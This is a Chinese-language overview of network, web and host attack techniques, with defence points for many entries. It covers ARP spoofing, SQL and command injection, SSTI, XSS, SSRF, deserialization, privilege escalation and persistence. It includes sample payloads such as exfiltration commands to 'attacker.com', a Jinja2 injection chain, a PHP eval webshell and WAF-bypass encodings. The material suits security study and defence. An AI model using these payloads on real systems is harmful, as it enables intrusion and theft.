1.1 数据链路层攻击
ARP 欺骗（ARP 缓存投毒）
攻击原理：利用 ARP 协议无身份验证的缺陷，向目标主机发送伪造的 ARP 应答包，将网关 IP 映射到攻击者 MAC 地址，实现中间人攻击或流量劫持。

高级利用：结合 arpspoof、ettercap 实现全双工转发，使通信不中断，配合 SSLstrip 降级 HTTPS 至 HTTP，窃取明文凭证。

防御要点：动态 ARP 检测 (DAI)、静态 ARP 绑定、划分 VLAN、部署 ARP 防火墙。

MAC 地址欺骗
攻击原理：修改本机 MAC 地址，伪造成已授权设备，绕过基于 MAC 的访问控制。

深度绕过：伪造与合法设备完全相同的 MAC 和 IP，利用间隙发送免费 ARP 实现流量劫持，绕过 NAC 的策略限制。

防御要点：端口安全绑定、802.1X 认证、IP-MAC-端口三重绑定。

VLAN 跳跃攻击
攻击原理：通过双标签封装（Double Tagging）或交换机欺骗（Switch Spoofing）突破 VLAN 隔离。

攻击深化：利用 DTP（动态中继协议）协商建立 Trunk，将攻击主机接入全部 VLAN；双标记帧使二层交换机错误转发至目标 VLAN。

防御要点：关闭端口自动协商 Trunk、禁用未使用端口、设置 VLAN 访问列表、将所有用户端口设为 Access 模式。

1.2 网络层攻击
IP 地址欺骗
攻击原理：伪造数据包源 IP，冒充可信主机发送请求或放大攻击。

高级隐匿：配合反射放大攻击使用，隐藏攻击者真实 IP；在 DDoS 中采用随机化源 IP 规避黑名单。

防御要点：uRPF 反向路径校验、边界 ACL 过滤私有地址与保留地址。

ICMP 洪水攻击（Ping Flood）与 Smurf 攻击
经典变种：Smurf 利用广播地址伪造源 IP 为受害者，放大数十倍攻击流量；Fraggle 攻击使用 UDP 替代 ICMP。

现代演变：利用云服务器或僵尸网络发送海量 ICMP 包，结合其他协议混合洪水，绕过单一协议的限速策略。

防御：边界防火墙限制 ICMP 速率，禁用广播应答，部署流量清洗中心。

死亡之 Ping
发送超大畸形 ICMP 包（>65535 字节）导致旧系统崩溃；现代系统已修复，但仍可能通过分片重组绕过部分检测。

1.3 传输层攻击
SYN 洪水攻击（SYN Flood）
攻击深化：采用 SYN Cookie 绕过仅靠服务器自身防御；攻击者使用 SYN Proxy 方式伪造真实三次握手消耗资源；混合 SYN+ACK 反射形成 DDoS。

防御：启用 SYN Cookie、增大半连接队列、缩短超时、接入 DDoS 清洗服务。

UDP 洪水攻击
常与放大反射攻击结合：利用 DNS、NTP、Memcached、CLDAP、SNMP 等协议，构造伪造源 IP 的请求，实现数十至数万倍流量放大。

RST 重置攻击
嗅探 TCP 四元组信息后伪造 RST 包强制中断连接；可用于干扰长连接、即时通讯会话，结合中间人攻击可精准掐断特定用户。

端口扫描技术（信息收集基础）
全连接扫描：建立完整三次握手，精准但易被记录。

半开放扫描 (SYN 扫描)：仅发送 SYN，收到 SYN/ACK 即判定开放，隐蔽性强。

FIN/NULL/Xmas 扫描：利用异常标志位探测端口，穿透部分无状态防火墙。

慢速扫描：拉长扫描间隔，淹没在正常流量中，规避 IDS 频率检测。

第二章 Web 应用层核心攻击（深度展开）
2.1 注入类攻击
2.1.1 SQL 注入攻击（极深解析）
基础分类：数字型、字符型、搜索型、Cookie 注入、HTTP 头注入（User-Agent、Referer、X-Forwarded-For 等，扫描器易漏）。

盲注高级技巧：

布尔盲注：页面仅有正常/错误两种状态，利用 AND 1=1 与 AND 1=2 差异，逐字符猜解数据库名、表名、字段，常用 length()、substr() 结合二分法。

时间盲注：页面无任何差异，使用 sleep()、benchmark()、GET_LOCK() 等延时函数，通过响应时间差异判断真假；适用于完全无回显场景。

报错注入：利用 updatexml()、extractvalue()、floor() 等函数将查询结果以报错形式输出，速度快于盲注。

DNS/HTTP 带外注入 (OOB)：解决盲注效率极低的问题。通过 load_file() 向攻击者 DNS 服务器发起查询，或将 INTO OUTFILE 写入网络路径，或利用 UNC 路径强制 Windows 发起 SMB 请求，携带数据外传；在 MySQL 中可利用 OUTFILE 配合 DNS 日志直接获取结果。

变形与绕过：

宽字节注入：在 GBK 等编码下，用 %df%27 吃掉转义的反斜杠，绕过 addslashes() 防护，常见于 PHP + MySQL 中文环境。

二次注入：恶意 Payload 先存入数据库（如注册时），后续页面提取数据并直接拼接 SQL，触发注入；常规扫描器极易漏报。

堆叠注入：利用 ; 分隔多条 SQL 语句，实现增删改查、创建存储过程、调用 UDF 提权，甚至直接写 WebShell。

Order By / Limit 注入：无法使用 UNION 时，通过排序、分页偏移遍历数据；PROCEDURE ANALYSE() 等也可用于报错注入。

JSON / NoSQL 注入：向 JSON 数据中注入 {"$ne":""} 等运算符，绕过 MongoDB 等查询逻辑；$where 可执行 JS 代码。

绕过 WAF 与过滤：

关键字双写 (selselectect)、大小写变形、内联注释 (/*!50000SELECT*/)、URL 十六进制/Unicode 编码。

空格绕过：用 /**/、%09、%0A、%0D、%0C、反引号 `、括号 () 替代。

等价函数替换：sleep() 改用 benchmark() 或笛卡尔积延时；substring() 换 mid() 或 left()/right()。

注释符变形：#、--、;%00、%23 等组合使用。

参数污染 (HPP)：同一参数名多次提交，利用中间件解析差异拆分 Payload。

数据库高阶提权：

UDF 自定义函数提权：上传 .dll/.so 文件创建系统命令执行函数，直接获取服务器系统权限。

日志写 Shell：修改通用日志或慢查询日志路径至 Web 目录，在日志中写入 <?php eval()?> 一句话木马。

MOF 提权（Windows）：上传 MOF 文件实现计划任务执行。

存储过程提权：利用 xp_cmdshell (MSSQL)、EXECUTE IMMEDIATE 等执行系统命令。

MariaDB/MySQL 插件提权：利用插件函数执行命令或读取文件。

2.1.2 命令注入攻击（OS Command Injection）
无回显注入 (Blind Command Injection)：利用 DNS、HTTP、ICMP 带外通道将执行结果外传，例如 curl http://attacker.com/$(whoami) 或 ping -c 1 $(whoami).attacker.com。

分隔符变形绕过：&、&&、|、||、;、%0a（换行）、%0d、`、$() 嵌套执行。

空格过滤绕过：${IFS}、<>、{cmd,arg}、$IFS$9、%09 制表符替代。

通配符与编码绕过：*、?、[...] 通配文件名或参数；十六进制编码、Base64 编码命令再解码执行。

注入点：一切调用系统命令的功能（ping、traceroute、文件操作、邮件发送）均可能存在，GET/POST 外还应关注 HTTP 头（如 User-Agent 拼接入命令）。

2.1.3 代码注入与模板注入（SSTI）
服务端模板注入 (SSTI)：向模板引擎注入代码，导致远程代码执行。

Python (Jinja2 / Flask)：通过 {{''.__class__.__mro__[2].__subclasses__()}} 链式调用找到 os 或 subprocess 模块执行系统命令；配合魔术方法读取文件、反弹 Shell。

Java (Thymeleaf / Freemarker)：利用预定义函数执行命令或表达式注入。

Node.js (EJS / Pug)：注入 require('child_process').exec() 等。

PHP (Smarty / Twig)：利用模板函数执行任意代码。

表达式注入 (EL / OGNL 注入)：如 Struts2 OGNL 注入，利用 ognl.OgnlContext 执行任意命令。

函数禁用绕过：Python 沙箱逃逸利用 getattr、__globals__、__builtins__ 等获取内置函数；多种编码绕过字符串匹配。

防御：禁止动态执行用户可控字符串，限制模板引擎权限，使用无代码模板引擎。

2.1.4 XXE XML 外部实体注入
利用链：读取本地文件（file:///etc/passwd）、探测内网端口、发起 SSRF 攻击、执行 DoS 攻击。

变种：基于盲 XXE 的 Out-of-band 数据外带，通过参数实体从本地文件读取后拼接至外部 URL 请求。

高级绕过：XInclude 攻击、CDATA 包装、UTF-7 编码、将内容编码为 Base64 绕过过滤。

防御：禁用外部实体、禁用 DTD、升级解析器、使用 JSON 替代 XML。

2.1.5 LDAP 注入与 XPATH 注入
LDAP 注入可绕过认证、提取目录信息；XPATH 注入通过注入布尔运算符遍历 XML 节点数据。

2.2 跨站脚本攻击（XSS）深度解析
反射型、存储型、DOM 型
DOM 型 XSS：前端从 URL hash、localStorage、document.referrer 等污染源取值并直接渲染，不经过后端，WAF 难以拦截，需前端安全编码。

存储型 XSS 高阶利用：

窃取 Cookie、Session、JWT、localStorage 全部凭证，并即时发送至攻击者服务器。

伪造登录表单进行钓鱼，劫持管理员操作，结合 CSRF 一键越权添加管理员账号。

调用浏览器 API 获取摄像头、麦克风、地理位置、剪贴板数据。

BeEF 框架整合：利用钩子代码实现持续控制。

编码变形绕过过滤
绕过黑名单标签与属性：使用 SVG、MathML、<details>、<textarea> 等非标准元素。

多编码混用：HTML 实体编码（&#000;、&#x000;）、十六进制、Unicode 转义、Base64 外链。

突变 XSS (Mutation XSS)：浏览器解析时对畸形标记进行修复重构，导致最终 DOM 结构与正则过滤时不同，从而绕过 WAF。

Flash/SVG/PDF 内嵌 XSS：在 SVG 中嵌入 <script>，上传后作为图片载入触发。

CSP 绕过 XSS
利用错误配置：存在 unsafe-inline、unsafe-eval 则脚本可执行。

第三方可信域引入：CDN 上的 AngularJS、JSONP 回调函数可被利用执行任意 JS。

JSONP 劫持 + XSS：若 CSP 允许某可信域 JSONP 接口，可通过回调注入恶意代码。

CSS 注入辅助 XSS：通过 CSS 选择器窃取 CSRF Token 等。

XS-Leaks（侧信道信息泄露）
无完整 JS 执行权限时，通过跨域资源加载、错误状态码、响应耗时、帧计数等方式暴力遍历用户隐私数据（如好友列表、订单号等）。

2.3 CSRF 跨站请求伪造
利用方式：在恶意页面构造自动提交的表单，向目标站点发起修改密码、转账、发布内容等请求，浏览器自动携带 Cookie。

Token 绕过：通过 CSRF 结合 XSS 读取 Token；利用会话固定攻击；部分框架 Token 校验逻辑缺陷。

SameSite Cookie 绕过：利用顶层导航（GET 请求）或 POST 转为 JSON 格式等。

2.4 点击劫持与 CORS 配置不当
点击劫持进阶：多击劫持、拖放劫持，配合 iframe 透明层诱导用户完成操作。

CORS 错误配置：Access-Control-Allow-Origin: * 或反射型 Origin 设置，导致任意网站可跨域读取敏感数据；利用 null Origin 源绕过。

2.5 文件与资源访问类攻击
2.5.1 SSRF 服务端请求伪造（高阶穿透）
协议滥用：

file:// 读取本地任意敏感文件（/etc/passwd、源码、配置文件）。

gopher:// 构造任意 TCP 数据流，攻击内网 Redis、MySQL、FastCGI、Zabbix、Memcached 等。

dict:// 探测内网端口、向 Redis 写入数据。

netdoc://、jar:// 等 Java 特有协议。

IP 格式绕过：十进制 IP、八进制、十六进制、IPv6、短地址、域名解析重定向（302 跳转至内网）。

DNS 重绑定：同一个域名交替解析到外网和内网 IP，绕过域名白名单限制，实现对内网资产的持续探测与攻击。

FastCGI 攻击：通过 gopher 协议调用内网 PHP-FPM，直接写入 WebShell 至任意目录，无需知晓网站路径即可拿权限。

Redis 未授权批量利用：写入 SSH 公钥、计划任务反弹 Shell、写入 Web 木马。

防御：禁止内网地址、协议白名单、请求过滤、隔离云环境元数据接口（169.254.169.254）。

2.5.2 任意文件上传漏洞（高级绕过）
条件竞争上传：并发高频请求，在服务器校验完成但未删除文件的时间窗口内执行脚本。

配置文件注入：上传 .htaccess 或 .user.ini 文件，将图片后缀解析为 PHP，或突破 open_basedir 限制。

文件名绕过：双后缀（shell.php.jpg）、点空格点绕过（shell.php. .）、NTFS 备用数据流 (shell.php::$DATA)、Unicode 等效字符。

内容绕过：图片马结合文件包含漏洞二次解析；修改 MIME Type 和文件头魔术字绕过校验。

无文件写马：通过 SSRF 或命令注入直接将内容写入 Web 目录。

2.5.3 任意文件读取/下载与目录穿越
路径穿越绕过：多层 ../、URL 双重编码 (%252e%252e%252f)、Unicode 变形 (..%c0%af)、Windows 绝对路径（C:\windows\win.ini）。

PHP 伪协议利用：php://filter/read=convert.base64-encode/resource=index.php 读取源码；php://input 执行任意代码（需要 allow_url_include）。

软链接/符号链接：利用应用文件访问功能读取任意文件。

防御：路径白名单、限制访问目录、禁用危险协议、路径规范化。

2.5.4 文件包含漏洞（LFI/RFI）
高阶利用：

使用 php://filter 读源码，php://input 直接写入后门。

phar:// 伪协议配合 Phar 反序列化实现任意代码执行。

zip:// 或 compress.zlib:// 加载上传的压缩包内脚本。

远程文件包含 (RFI) 加载外部恶意代码，直接 getshell。

日志包含：将恶意代码写入 Web 访问日志或系统日志，再利用 LFI 执行。

Session 文件包含：控制 Session 内容后包含 Session 文件。

2.6 反序列化漏洞（顶级高危）
Java 反序列化：

常见组件：Fastjson、Jackson、Shiro RememberMe、WebLogic、JBoss、JDK 原生序列化。

利用：构造 POP 链，即使对象字段不可控也能触发命令执行；无需回显时可利用内存马或出网探测。

绕过：Jackson 中利用多态类型指定；Fastjson 的 @type 注入与各版本 tricks。

PHP 反序列化：

利用魔术方法 (__destruct, __wakeup, __toString 等) 构造 POP 链。

Phar 反序列化：phar:// 协议在文件操作函数中自动触发反序列化，即使仅操作文件也可代码执行。

Session 反序列化：通过上传序列化 Payload 到 Session 文件，触发会话处理函数反序列化。

Python 反序列化：Pickle、jsonpickle、PyYAML 等，构造 __reduce__ 方法执行系统命令；绕过沙箱加载恶意模块。

防御：禁止反序列化不可信数据、使用安全序列化格式（JSON）、组件升级、严格类白名单。

2.7 业务逻辑漏洞（扫描器极难检测）
支付逻辑篡改：修改金额、数量、商品编号，实现负数购买或 0 元支付。

密码重置越权：修改目标用户的 ID 或手机号参数重置他人密码；重置链接 Token 可预测。

验证码缺陷：验证码不刷新、可复用、前端回显、OCR 识别绕过。

越权操作：

水平越权：枚举 ID 遍历全站数据（订单号、用户资料）。

垂直越权：修改 Cookie、Session 中的角色字段提权；直接访问隐藏管理接口。

条件竞争与并发漏洞：重复下单、无限领券、重复提现、并发转账。

接口限流绕过：批量注册、短信轰炸，通过 IP 轮换、添加空白字符等方式绕过频率限制。

2.8 应用层拒绝服务攻击（CC 攻击与慢速攻击）
CC 攻击：构造大量正常但资源消耗大的动态请求，打满 CPU/DB 连接。

慢速攻击：Slowloris 慢速发送请求头，Slow POST 慢速发送请求体，RUDY 慢速读取，耗尽连接数。

HTTP/2 快速重置：利用流重置取消，消耗服务端资源。

防御：限制连接超时、单 IP 连接数限制、应用层防火墙、动静分离、缓存。

第三章 主机与操作系统层攻击（高阶深化）
3.1 弱口令与暴力破解
针对 SSH、RDP、MySQL、Redis、MongoDB、Tomcat 等常用服务进行字典暴力破解，可结合令牌爆破工具（Hydra、Medusa、Ncrack）。

密码喷洒攻击：针对多个账户尝试少数常见密码，避免账户锁定。

3.2 未授权访问与配置漏洞
Redis 未授权：写入 SSH 公钥、计划任务反弹 Shell、直接写 WebShell、利用主从复制 RCE。

MongoDB/Elasticsearch 未授权：脱库、篡改数据、执行系统命令。

Docker API 未授权：远程执行容器命令，挂载宿主机目录逃逸。

Hadoop/YARN 未授权：直接提交任务执行任意命令。

3.3 内存与缓冲区溢出漏洞
栈溢出、堆溢出：劫持 EIP/RIP，通过 ROP 链绕过 ASLR 和 DEP。

格式化字符串：读取栈内容、写任意地址。

UAF (Use-After-Free) 与类型混淆：配合堆风水利用，实现代码执行。

3.4 权限提升攻击（提权全链路）
内核提权：利用系统未修复的本地漏洞（Dirty Cow、OverlayFS 等）获取 root/System 权限。

服务与计划任务提权：权限配置错误的服务，替换服务二进制文件或劫持 DLL；高权限的计划任务执行可写脚本。

数据库提权：通过 UDF、MOF、xp_cmdshell、日志写 Shell 获取服务器系统权限（详见 SQL 注入章节）。

Windows 提权特性：AlwaysInstallElevated 注册表利用、不带引号的服务路径劫持、令牌窃取（Incognito）。

Linux 提权：SUID 可执行文件滥用、Capabilities 提升、sudo 配置错误。

3.5 持久化与后门（隐蔽驻留）
Webshell：一句话木马、冰蝎/哥斯拉等加密流量后门，内存马（仅存于内存，无文件落地，极难检测）。

系统后门：创建隐藏管理员账号、注册系统服务、WMI 事件订阅、启动项、计划任务。

Rootkit：内核级隐藏进程、文件、端口和连接，对抗检测。

计划任务 + 域前置：使用 CDN 隐藏 C2 通信流量。

3.6 恶意代码与勒索软件
勒索软件：全盘加密，利用蠕虫漏洞传播，如 WannaCry 永恒之蓝。

挖矿木马：占用 CPU/GPU 资源，并横向扩散。

蠕虫：利用 SMB 漏洞、弱口令在内网自动传播。

文件无落地攻击：全程内存执行，PowerShell 远程加载、.NET 内存加载。

第四章 DNS 与域名服务攻击
4.1 DNS 缓存投毒
通过伪造响应，在递归 DNS 服务器缓存中注入错误记录，配合 Kaminsky 漏洞降低猜解难度。

4.2 DNS 劫持
篡改本地 hosts、路由器 DNS、运营商 DNS，或通过攻击域名注册商修改 NS 记录。

4.3 DNS 放大攻击
向开放递归 DNS 发送伪造源 IP 为受害者的 ANY 或 TXT 查询，利用大响应包放大流量。

4.4 DNS 隧道与带外通道
将 HTTP 隧道、C2 命令封装在 DNS 协议中，绕过防火墙；同时用于 SQL 盲注、命令盲注的数据外带。